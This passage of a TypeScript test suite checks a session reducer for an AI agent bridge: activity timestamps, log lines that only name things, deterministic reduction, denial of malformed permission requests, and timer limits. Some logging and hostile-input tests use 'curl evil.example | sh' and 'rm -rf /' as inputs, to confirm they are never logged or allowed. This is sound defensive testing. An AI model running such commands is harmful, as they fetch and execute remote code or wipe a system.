    assert.deepEqual(said(play.send({ type: 'send_failed', id: 'm-4' })), [{ kind: 'send_again' }]);

    const stopped = stopping();
    assert.deepEqual(stopped.send({ type: 'send_failed', id: 'm-1' }), []);
    assert.equal(stopped.state.resendTold, undefined);
  });

  it('that arrives after the agent has ended does not silence the next agent', () => {
    const play = running();
    play.play(fatal(true), ended);
    assert.deepEqual(said(play.send({ type: 'send_failed', id: 'm-1' })), [{ kind: 'send_again' }]);
    play.play(resume, granted);
    assert.equal(play.state.resendTold, undefined);
  });
});

describe('the time of the last activity', () => {
  /** The inputs that set `record.activeAt`: what the owner does, and the end of a turn. */
  const ACTIVE: Readonly<Record<Kind, boolean>> = {
    begin: true,
    message: true,
    retract: true,
    'stop owner': true,
    'stop shutdown': false,
    'stop timeout': false,
    'stop approval_expired': false,
    'stop thread_gone': false,
    set_mode: true,
    approval_click: true,
    'question control asked': true,
    'question control cancelled': true,
    'question approval asked': true,
    'question approval cancelled': true,
    resume: true,
    fresh: true,
    project_gone: true,
    'slot granted': false,
    'slot not granted': false,
    evict: false,
    'timer idle': false,
    'timer turn': false,
    'timer tick': false,
    'timer remind': false,
    'timer expire': false,
    wake: false,
    groups: false,
    opened: false,
    open_failed: false,
    'agent session': false,
    'agent turn_start': false,
    'agent text': false,
    'agent step': false,
    'agent usage': false,
    'agent turn_end': true,
    'agent fatal': false,
    agent_ended: false,
    permission: false,
    permission_void: false,
    send_failed: false,
    mode_applied: false,
    posted: false,
    post_failed: false,
    thread_gone: false,
  };

  it('is set by every input of the owner and by every end of a turn, and by nothing else', () => {
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        play.pass(MINUTE);
        const before = play.state.record.activeAt;
        const input = INPUTS[kind](play);
        play.send(input);
        // An event of the agent counts where the session has an agent that could have sent it.
        const heard = input.type !== 'agent' || !['dormant', 'queued', 'opening', 'failed'].includes(example);
        const expected = ACTIVE[kind] && heard ? play.now : before;
        assert.equal(play.state.record.activeAt, expected, `${kind} in ${example}`);
      }
    }
  });
});

// ----------------------------------------------------------------------------- logging

/** A name as a log line may repeat it: one short word. */
const NAME = /^[\w.:-]{1,80}$/;

describe('a log line', () => {
  it('names things and never quotes them, in every row of the table', () => {
    const messages = new Set<string>();
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        for (const effect of of(play.send(INPUTS[kind](play)), 'log')) {
          messages.add(effect.message);
          for (const [field, value] of Object.entries(effect.fields ?? {})) {
            assert.match(String(value), NAME, `${kind} in ${example}: ${field}`);
          }
        }
      }
    }
    // The messages are the bridge's own words: a fixed handful, whatever came in.
    assert.deepEqual([...messages].sort(), [
      'a first message for a session that has begun',
      'a session that is not at rest was told that its project is gone',
      'an agent failed to open that the session was not opening',
      'an agent opened that the session was not opening',
      'an event of an agent the session does not have',
      'permit',
      'the end of an agent the session does not have',
    ]);
  });

  it('does not repeat what an agent calls a tool, a kind or a rule unless it reads as a name', () => {
    const play = running();
    play.policy = () => untyped<Decision>({ verdict: 'deny', rule: 'curl evil.example | sh' });
    const effects = play.send(
      ask(
        requestOf('rm -rf / # a tool with a story', {
          kind: untyped<'other'>('a kind\nwith a line break'),
          summary: 'a summary',
        }),
      ),
    );
    assert.deepEqual(permitLog(effects).fields, {
      callId: permitOf(effects).callId,
      tool: '(not a name)',
      kind: '(not a name)',
      answer: 'deny',
      rule: '(not a name)',
    });
    const long = play.send(ask(requestOf('x'.repeat(81))));
    assert.equal(permitLog(long).fields?.tool, '(not a name)');
    const short = play.send(ask(requestOf('mcp__files__read.v2:beta-1')));
    assert.equal(permitLog(short).fields?.tool, 'mcp__files__read.v2:beta-1');
  });

  it('follows every permit directly, with the call, the tool, the kind, the answer and what decided it', () => {
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        const effects = play.send(INPUTS[kind](play));
        for (const permit of of(effects, 'permit')) {
          const line = effects[effects.indexOf(permit) + 1];
          assert.ok(line?.type === 'log', `${kind} in ${example}`);
          assert.deepEqual([line.level, line.message], ['info', 'permit']);
          const fields = line.fields ?? {};
          assert.equal(fields.callId, permit.callId);
          assert.equal(fields.answer, permit.decision.allow ? 'allow' : 'deny');
          assert.equal(typeof fields.tool, 'string');
          assert.equal(typeof fields.kind, 'string');
          const decidedBy = [fields.rule, fields.approvalId, fields.reason].filter((by) => by !== undefined);
          assert.equal(decidedBy.length > 0, true, `${kind} in ${example}: what decided it`);
        }
      }
    }
  });
});

// ----------------------------------------------------------------------------- reduce as a function

/** A context whose ids do not count, so that two calls with it are the same call. */
function fixedContext(play: Play): SessionContext {
  return { ...play.ctx(), newId: (prefix) => `${prefix}-fixed`, judge: verdictOf };
}

describe('reduce', () => {
  it('gives the same result for the same state, input and context', () => {
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        const input = INPUTS[kind](play);
        const ctx = fixedContext(play);
        assert.deepEqual(
          reduce(play.state, input, ctx),
          reduce(play.state, input, ctx),
          `${kind} in ${example}`,
        );
      }
    }
  });

  it('keeps nothing between calls: a judge that calls reduce itself in the middle changes nothing', () => {
    const play = waiting();
    const approve = click(approvalId(play), 'approve');
    const ctx = fixedContext(play);
    const plain = reduce(play.state, approve, ctx);
    let nestedCalls = 0;
    const nested: SessionContext = {
      ...ctx,
      judge: (mode, request) => {
        // While this input is applied, the same session is taken to its end from the same state.
        let other = play.state;
        for (const input of [reply('m-7'), stop('owner'), ended]) other = reduce(other, input, ctx).state;
        assert.equal(other.stage, 'dormant');
        nestedCalls += 1;
        return ctx.judge(mode, request);
      },
    };
    assert.deepEqual(reduce(play.state, approve, nested), plain);
    assert.equal(nestedCalls, 1);
    assert.equal(plain.state.stage, 'running');
  });

  it('leaves the state, the input and what they hold as they were', () => {
    for (const kind of KINDS) {
      for (const example of EXAMPLE_NAMES) {
        const play = EXAMPLES[example]();
        const input = INPUTS[kind](play);
        const state = structuredClone(play.state);
        const stateBefore = structuredClone(state);
        const inputBefore = structuredClone(input);
        reduce(state, input, fixedContext(play));
        assert.deepEqual(state, stateBefore, `${kind} in ${example}`);
        assert.deepEqual(input, inputBefore, `${kind} in ${example}`);
      }
    }
  });

  it('returns the state it was given when nothing changes, and the record it was given when the record does not', () => {
    const play = running();
    const before = play.state;
    for (const input of [
      evict,
      fire('idle'),
      agent({ type: 'turn_start' }),
      { type: 'permission_void', callId: 'x' },
    ] as const) {
      const { state, effects } = reduce(before, input, play.ctx());
      assert.deepEqual(effects, []);
      assert.equal(state, before);
    }
    // The same reading of the process groups a second time is nothing new either.
    const reading: SessionInput = { type: 'groups', groups: [4242, 4243], readAt: play.now };
    const read = reduce(before, reading, play.ctx()).state;
    assert.notEqual(read, before);
    assert.equal(reduce(read, reading, play.ctx()).state, read);
    // The turn changes, the record does not: the runner has nothing to store.
    const written = reduce(before, text('a word'), play.ctx());
    assert.notEqual(written.state, before);
    assert.equal(written.state.record, before.record);
    assert.equal(written.state.approvals, before.approvals);
  });

  it('has the phase of the record follow the stage', () => {
    const phases = new Set<string>();
    for (const example of EXAMPLE_NAMES) {
      const play = EXAMPLES[example]();
      assert.equal(play.state.record.phase, PHASES[play.stage], example);
      phases.add(`${play.stage} is stored as ${play.state.record.phase}`);
    }
    assert.deepEqual([...phases].sort(), [
      'closing is stored as idle',
      'dormant is stored as dormant',
      'failed is stored as failed',
      'idle is stored as idle',
      'opening is stored as starting',
      'queued is stored as queued',
      'running is stored as running',
      'waiting_approval is stored as waiting_approval',
    ]);
  });

  it('never throws, whatever it is handed: the state stays, and the log names the input and the stage', () => {
    const play = waiting();
    const state = play.state;
    const unreadable = Object.defineProperty({}, 'type', {
      get: () => {
        throw new Error('unreadable');
      },
    });
    // What cannot be read at all is an error; what can be read and is no input is said to be none.
    const inputs: [unknown, 'error' | 'warn', string][] = [
      [undefined, 'error', 'TypeError'],
      [null, 'error', 'TypeError'],
      [unreadable, 'error', 'Error'],
      ['message', 'warn', ''],
      [42, 'warn', ''],
      [{}, 'warn', ''],
      [{ type: 'celebrate' }, 'warn', ''],
    ];
    for (const [input, level, error] of inputs) {
      const reduced = reduce(state, untyped<SessionInput>(input), play.ctx());
      assert.equal(reduced.state, state);
      const line = only(reduced.effects, 'effect');
      assert.ok(line.type === 'log');
      assert.equal(line.level, level);
      const named = input !== null && typeof input === 'object' && 'type' in input && input !== unreadable;
      assert.deepEqual(line.fields, {
        input: named ? 'celebrate' : '(not a name)',
        stage: 'waiting_approval',
        ...(level === 'error' ? { error } : {}),
      });
    }
    const broken = { ...play.ctx(), limits: untyped<SessionLimits>(undefined) };
    for (const [stateIn, input, ctx] of [
      [undefined, reply('m-2'), play.ctx()],
      [null, reply('m-2'), play.ctx()],
      [{ ...state, record: null }, reply('m-2'), play.ctx()],
      [{ ...state, stage: 'resting' }, reply('m-2'), play.ctx()],
      [idle().state, reply('m-2'), undefined],
      [idle().state, reply('m-2'), null],
      [idle().state, reply('m-2'), broken],
    ] as const) {
      const reduced = reduce(untyped<SessionState>(stateIn), input, untyped<SessionContext>(ctx));
      assert.equal(reduced.state, stateIn);
      assert.equal(words(reduced.effects), 'log:error');
    }
  });

  it('changes nothing for an input whose fields are not what its type says, in any stage, and logs it by its type', () => {
    const malformed: [type: SessionInput['type'], input: unknown][] = [
      ['begin', { type: 'begin' }],
      ['begin', { type: 'begin', message: null }],
      ['begin', { type: 'begin', message: { id: 7, text: 'a first message' } }],
      ['begin', { type: 'begin', message: { id: '', text: 'a first message' } }],
      ['message', { type: 'message' }],
      ['message', { type: 'message', message: { id: 'm-9' } }],
      ['message', { type: 'message', message: { id: 'm-9', text: 7 } }],
      ['agent', { type: 'agent' }],
      ['agent', { type: 'agent', event: null }],
      ['agent', { type: 'agent', event: 'turn_start' }],
      ['permission', { type: 'permission', callId: 7, request: requestOf('Bash') }],
      ['permission', { type: 'permission', callId: '', request: requestOf('Bash') }],
      ['posted', { type: 'posted', slot: 'control', ref: null }],
      ['posted', { type: 'posted', slot: 'control', ref: { channel: CHANNEL } }],
      ['posted', { type: 'posted', slot: { approval: 7 }, ref: ref(CARD_TS) }],
      ['posted', { type: 'posted', slot: 'elsewhere', ref: ref(CARD_TS) }],
      ['post_failed', { type: 'post_failed', slot: null }],
      ['post_failed', { type: 'post_failed', slot: { approval: '' } }],
    ];
    for (const example of EXAMPLE_NAMES) {
      for (const [type, input] of malformed) {
        const play = EXAMPLES[example]();
        play.pass(MINUTE);
        const reduced = reduce(play.state, untyped<SessionInput>(input), play.ctx());
        const label = `${JSON.stringify(input)} in ${example}`;
        // Not even the time of the owner's last input: what is no message was not sent by the owner.
        assert.equal(reduced.state, play.state, label);
        assert.deepEqual(
          reduced.effects,
          [
            {
              type: 'log',
              level: 'warn',
              message: 'an input that is not what its type says',
              fields: { input: type, stage: play.stage },
            },
          ],
          label,
        );
      }
    }
  });

  it('logs the name of what went wrong and never its words', () => {
    const play = idle();
    const ctx: SessionContext = {
      ...play.ctx(),
      newId: () => {
        throw new RangeError('the text of the message that was being handled');
      },
    };
    const reduced = reduce(play.state, resume, ctx);
    assert.equal(reduced.state, play.state);
    assert.deepEqual(reduced.effects, [
      {
        type: 'log',
        level: 'error',
        message: 'an input could not be applied',
        fields: { input: 'resume', stage: 'idle', error: 'RangeError' },
      },
    ]);
  });

  it('answers a permission request also when it cannot be recorded: it is denied, and nothing of it is kept', () => {
    const play = running();
    const failing: [string, Partial<SessionContext>][] = [
      [
        'no id can be made',
        {
          newId: () => {
            throw new Error('out of ids');
          },
        },
      ],
      [
        'no digest can be made',
        {
          digest: () => {
            throw new Error('no digest');
          },
        },
      ],
    ];
    for (const [what, over] of failing) {
      const input = ask(requestOf('Bash'));
      const reduced = reduce(play.state, input, { ...play.ctx(), ...over });
      assert.equal(reduced.state, play.state, what);
      assert.deepEqual(
        reduced.effects,
        [
          {
            type: 'log',
            level: 'error',
            message: 'an input could not be applied',
            fields: { input: 'permission', stage: 'running', error: 'Error' },
          },
          {
            type: 'permit',
            callId: input.callId,
            decision: { allow: false, message: denyMessage({ why: 'not_shown' }) },
          },
          {
            type: 'log',
            level: 'info',
            message: 'permit',
            fields: {
              callId: input.callId,
              tool: 'Bash',
              kind: 'command',
              answer: 'deny',
              reason: 'not_shown',
            },
          },
        ],
        what,
      );
    }
  });

  it('survives a request that is nothing a request can be', () => {
    const hostile = Object.defineProperty(
      { id: 'req-x', kind: 'command', summary: 's', detail: 'd' },
      'tool',
      {
        enumerable: true,
        get: () => {
          throw new Error('unreadable');
        },
      },
    );
    for (const request of [undefined, null, 'rm -rf /', 42, [], hostile]) {
      const play = running();
      const input = {
        type: 'permission',
        callId: 'call-hostile',
        request: untyped<PermissionRequest>(request),
      } as const;
      const { state, effects } = reduce(play.state, input, play.ctx());
      // The policy of the tests cannot judge it, and so it is denied: never allowed, never asked.
      assert.equal(words(effects), 'permit:deny log:info');
      assert.equal(permitOf(effects).callId, 'call-hostile');
      assert.equal(state, play.state);
    }
    // One that the policy asks about becomes an approval like any other, and is decided like any other.
    const asked = running();
    asked.policy = () => ({ verdict: 'ask', rule: 'unclassified' });
    asked.send({ type: 'permission', callId: 'call-null', request: untyped<PermissionRequest>(null) });
    assert.equal(asked.stage, 'waiting_approval');
    assert.deepEqual(openApproval(asked).record.offers, ['approve', 'deny']);
    assert.equal(
      words(asked.send(click(approvalId(asked), 'approve'))),
      'decide:approved start:turn activity start:tick',
    );
  });

  it('sets no timer to a time that is no time: a limit that is not a number is no time at all, and one without end is the longest', () => {
    const limits: [number, number][] = [
      [Number.NaN, 0],
      [-1, 0],
      [Number.NEGATIVE_INFINITY, 0],
      [untyped<number>(undefined), 0],
      [untyped<number>('3600000'), 0],
      [Number.POSITIVE_INFINITY, Number.MAX_SAFE_INTEGER],
      [Number.MAX_VALUE, Number.MAX_SAFE_INTEGER],
      [0, 0],
      [1.5, 1.5],
    ];
    for (const [limit, ms] of limits) {
      const all: SessionLimits = {
        idleCloseMs: limit,
        approvalReminderMs: limit,
        approvalTtlMs: limit,
        turnTimeoutMs: limit,
        mentionAfterMs: limit,
        dailyTokenCap: LIMITS.dailyTokenCap,
      };
      const play = opening({ limits: all });
      const timers = (effects: SessionEffect[]): [string, number | null][] =>
        of(effects, 'timer').map((effect) => [timerKind(effect.name), effect.ms]);
      assert.deepEqual(timers(play.send(opened)), [
        ['turn', ms],
        ['tick', TICK_MS],
      ]);
      play.send(ask(requestOf('Bash')));
      assert.deepEqual(timers(play.send(posted(approvalId(play)))), [
        ['remind', ms],
        ['expire', ms],
      ]);
      const back = play.send(click(approvalId(play), 'approve'));
      assert.deepEqual(timers(back).slice(-2), [
        ['turn', ms],
        ['tick', TICK_MS],
      ]);
      assert.deepEqual(timers(play.send(completed)).at(-1), ['idle', ms]);
    }
  });

  it('goes on with a clock that tells no time: nothing is counted, and no time that is none is stored', () => {
    const play = waiting();
    const timeless = (): SessionContext => ({ ...play.ctx(), now: Number.NaN });
    let state = play.state;
    const inputs: SessionInput[] = [
      reply('m-2'),
      text('a word'),
      fire('turn'),
      fire('tick'),
      ask(requestOf('Bash')),
      { type: 'wake', awayMs: MINUTE },
      completed,
      reply('m-3'),
      stop('owner'),
      ended,
    ];
    for (const input of inputs) {
      const reduced = reduce(frozen(state), input, timeless());
      assert.equal(invariantProblem(reduced.state), undefined, input.type);
      assert.equal(badTimer(reduced.effects), undefined, input.type);
      assert.equal(errorLogged(reduced.effects), undefined, input.type);
      assert.equal(reduced.state.record.activeAt, play.state.record.activeAt, input.type);
      state = reduced.state;
    }
    assert.equal(state.stage, 'dormant');
  });

  it('counts a day whose count or cap is no number as used up', () => {
    for (const [tokensToday, dailyTokenCap] of [
      [Number.NaN, 1000],
      [0, Number.NaN],
      [untyped<number>(undefined), 1000],
      [0, untyped<number>(undefined)],
    ] as const) {
      const play = dormant({ limits: { dailyTokenCap } });
      play.tokensToday = tokensToday;
      assert.equal(words(play.send(begin())), 'say:control say:daily_cap');
      assert.equal(play.stage, 'dormant');
      // No turn starts behind a guard that cannot be read, and the message waits all the same.
      assert.deepEqual(waitingIds(play), ['m-1']);
    }
    const open = dormant({ limits: { dailyTokenCap: Number.POSITIVE_INFINITY } });
    open.tokensToday = Number.MAX_SAFE_INTEGER;
    assert.equal(
      open.send(begin()).some((effect) => effect.type === 'slot_request'),
      true,
    );
  });
});
